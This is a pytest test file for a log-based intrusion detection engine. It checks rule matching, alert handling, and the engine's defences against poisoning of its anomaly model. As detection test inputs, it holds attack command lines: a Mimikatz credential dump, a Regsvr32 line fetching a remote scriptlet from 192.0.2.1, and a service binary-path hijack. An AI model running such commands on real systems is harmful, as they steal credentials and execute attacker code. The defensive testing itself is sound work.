import itertools
import json
import os
import subprocess
import sys
import time

import pandas as pd
import pytest
from conftest import ROOT, normal_events

from primary.model_health import CANARY_EVENTS
from primary.rule_engine import RuleEngine
from unified_engine import UnifiedEngine


def login_failure(second: int, source: str = "192.0.2.1") -> dict:
    return {"event_id": 4625, "timestamp": f"2026-11-02T10:00:{second:02}Z", "SubjectUserName": "root",
            "computer": "web", "IpAddress": source}


MIMIKATZ = {"event_id": 4688, "timestamp": "2026-11-02T10:00:00Z", "SubjectUserName": "bob", "computer": "ws1",
            "NewProcessName": "mimikatz.exe", "CommandLine": "mimikatz.exe sekurlsa::logonpasswords"}


def test_one_failed_login_is_not_a_burst(engine):
    assert engine.process_event(login_failure(0)) is None


def test_five_failed_logins_are(engine):
    alerts = [engine.process_event(login_failure(s)) for s in range(5)]
    assert alerts[:4] == [None] * 4
    assert alerts[4] is not None


def test_failures_from_different_sources_do_not_add_up(engine):
    assert not any(engine.process_event(login_failure(s, f"192.0.2.{s}")) for s in range(9))


def test_alert_is_as_severe_as_its_rule(engine):
    assert engine.process_event(MIMIKATZ).severity == "CRITICAL"


def test_repeats_merge_by_event_time(engine):
    assert engine.process_event(MIMIKATZ)
    assert engine.process_event({**MIMIKATZ, "timestamp": "2026-11-02T10:05:00Z"}) is None
    assert engine.process_event({**MIMIKATZ, "timestamp": "2026-11-02T14:00:00Z"})


def test_maintenance_mode_is_silent(engine):
    engine.enable_maintenance_mode(5)
    assert engine.process_event(MIMIKATZ) is None


def test_attacks_are_not_learned(engine):
    engine.process_event(MIMIKATZ)
    assert len(engine.scorer._buffer) == 0


def test_rule_engines_do_not_share_rules():
    first, second = RuleEngine(), RuleEngine()
    first.rules.clear()
    assert second.rules


@pytest.mark.parametrize("command, fires", [
    ("net user /domain", True), ("net.exe localgroup administrators", True), (r'"c:\windows\system32\net1.exe" user bob', True),
    ("dotnet user-secrets list", False), ("telnet group", False),
])
def test_listing_accounts(command, fires):
    fired = RuleEngine().evaluate({"event_id": 4688, "CommandLine": command})["fired_rules"]
    assert [r["name"] for r in fired] == ["Net User/Group Enumeration"] * fires


@pytest.mark.parametrize("program, command, name", [
    ("regsvr32.exe", "regsvr32 /s /u /i:http://192.0.2.1/x.sct scrobj.dll", "Regsvr32 Squiblydoo"),
    ("regsvr32.exe", "regsvr32 /s /n file.dll", "Regsvr32 Squiblydoo"), ("regsvr32.exe", "regsvr32 /u /s file.dll", None),
    ("sc.exe", "sc config spooler binpath= c:\\x.exe", "Service Binary Path Modification"), ("sc.exe", "sc query binpath", None),
])
def test_order_of_arguments(program, command, name):
    fired = RuleEngine().evaluate({"event_id": 4688, "CommandLine": command, "NewProcessName": program})["fired_rules"]
    assert [r["name"] for r in fired] == [name] * (name is not None)


@pytest.mark.parametrize("piece", ["/s", "rm ", "config ", "net ", "powershell -e", "process  ", "| "])
def test_no_command_line_takes_long(engine, piece):
    event = {"event_id": 4688, "CommandLine": piece * (200_000 // len(piece)), "NewProcessName": "regsvr32 sc.exe wmic certutil"}
    started = time.perf_counter()
    engine.process_event(event)
    assert time.perf_counter() - started < 2


def test_stored_alerts_can_be_asked_for_by_severity(engine):
    engine.process_event(MIMIKATZ)
    engine.process_event({"event_id": 5140, "timestamp": "2026-11-02T12:00:00Z", "SubjectUserName": "bob", "computer": "ws1"})
    assert [a["severity"] for a in engine.alerts.load()] == ["CRITICAL", "MEDIUM"]
    assert [a["severity"] for a in engine.alerts.load("HIGH")] == ["CRITICAL"]


def test_daily_and_weekly_run(engine):
    daily = engine.run_daily(pd.DataFrame(normal_events(1200)))
    assert len(daily["scored_df"]) == 1200
    assert daily["health_check"]["status"] == "HEALTHY"
    assert engine.run_weekly()["verdict"] == "CLEAN"  # keeps a copy to compare with
    second = engine.run_weekly()
    assert second["verdict"] == "CLEAN" and second["signals"]["sensitivity_delta"] == 0


def test_a_gap_in_a_log_is_not_a_name(engine):
    # a table fills the gaps in its rows with nan
    cleared = {"event_id": 1102, "timestamp": "2026-11-02T12:00:00Z", "computer": "ws1"}
    result = engine.run_daily(pd.DataFrame([*normal_events(60), cleared]))
    assert [(a.entity_name, a.entity_type) for a in result["alerts"]] == [("ws1", "host")]
    assert "nan" not in engine.scorer.state()["seen"]["users"]


def test_commands_on_a_console_with_few_letters(tmp_path):
    log = tmp_path / "day.json"
    log.write_text(json.dumps([*normal_events(60), {**MIMIKATZ, "SubjectUserName": "\u0438\u0432\u0430\u043d"}]), encoding="utf-8")

    def run(*args):
        done = subprocess.run([sys.executable, ROOT / "drift_detector" / "unified_engine.py", *args], cwd=tmp_path, capture_output=True,
                              env={**os.environ, "PYTHONIOENCODING": "cp1252"}, encoding="cp1252", timeout=120)
        assert done.returncode == 0, done.stderr
        return done.stdout

    assert "????: Mimikatz" in run("--full", str(log))
    alerts = run("--alerts", "--severity", "high")
    assert json.loads(alerts)["entity_name"] == "\u0438\u0432\u0430\u043d"
    assert json.loads(run("--status"))["ready"]
    assert json.loads(run("--audit-history"))["verdict"] == "CLEAN"


def taught(engine) -> None:
    """someone found a way around the learning filter and feeds it attacks for days."""
    engine.scorer.score_many([{**e, "timestamp": f"2026-11-{3 + i % 20:02}T10:00:00Z"} for i in range(330) for e in CANARY_EVENTS])


def test_a_model_that_was_taught_attacks_is_stopped_and_put_back(engine, tmp_path):
    engine.scorer.score_many(normal_events(1200))
    taught(engine)
    assert engine.health.is_frozen
    [audit] = engine.poison_detector.history()
    assert audit["verdict"] == "POISONED" and "went back to snapshot" in " ".join(audit["actions"])
    # it stays that way in another process, and is not lifted by an audit that is due the next minute
    later = UnifiedEngine(str(tmp_path / "health"), str(tmp_path / "alerts.jsonl"), str(tmp_path / "out"))
    assert later.health.is_frozen and not later.poison_detector.due()
    assert later.scorer.events_learned < 1200 and later.health.known_attacks() > 0.5
    learned = later.scorer.events_learned
    later.scorer.score_many(normal_events(100, seed=4))
    assert later.scorer.events_learned == learned
    # a week later nothing is wrong with the older copy
    assert later.run_weekly()["verdict"] == "CLEAN" and not later.health.is_frozen


def test_a_blind_spell_does_not_stop_the_model(engine, monkeypatch):
    engine.scorer.score_many(normal_events(1200))
    results = itertools.chain([0.7] * 20, [0.2] * 10, [0.7] * 20, [0.2] * 13, itertools.repeat(0.7))
    monkeypatch.setattr(engine.health, "known_attacks", lambda: next(results))
    for _ in range(62):
        engine.scorer.after_training()
        assert not engine.health.is_frozen
    engine.scorer.after_training()
    assert engine.health.is_frozen


@pytest.mark.parametrize("seed", range(1, 5))
def test_ordinary_traffic_never_stops_the_model(engine, seed):
    for start in range(0, 3000, 250):
        engine.scorer.score_many(normal_events(250, seed=seed * 100 + start))
        assert engine.run_weekly()["verdict"] in ("CLEAN", "WATCH")
    assert not engine.health.is_frozen
    assert engine.health.status()["snapshots"] == 1     # one a week, not one per training


def test_without_an_older_copy_it_only_stops(engine, monkeypatch):
    monkeypatch.setattr(engine.health, "take_snapshot", lambda: None)
    engine.scorer.score_many(normal_events(1200))
    taught(engine)
    assert engine.health.is_frozen
    assert "no older copy" in " ".join(engine.poison_detector.history()[0]["actions"])
    # and it does not start again by itself
    assert engine.run_weekly()["verdict"] == "POISONED" and engine.health.is_frozen


def test_signals_that_move_by_themselves_stop_nothing(engine):
    engine.scorer.score_many(normal_events(1200))
    # a week in which the known attacks score lower every day, as it happens on servers nobody tampered with
    engine.health.canary_days = [{"date": f"2026-11-0{d}", "status": "HEALTHY", "mean_canary_score": 0.9 - d / 15, "tests": 4}
                                 for d in range(1, 8)]
    result = engine.run_weekly()
    assert result["verdict"] == "WATCH" and "lower every day" in " ".join(result["findings"])
    assert not engine.health.is_frozen and result["actions"] == ["kept a copy to compare with from now on"]


def test_an_audit_before_the_first_result(engine):
    engine.scorer.score_many(normal_events(1050))   # enough events, but not trained on them yet
    assert not engine.health.grown and not engine.poison_detector.due()
    assert engine.run_weekly()["verdict"] == "CLEAN"
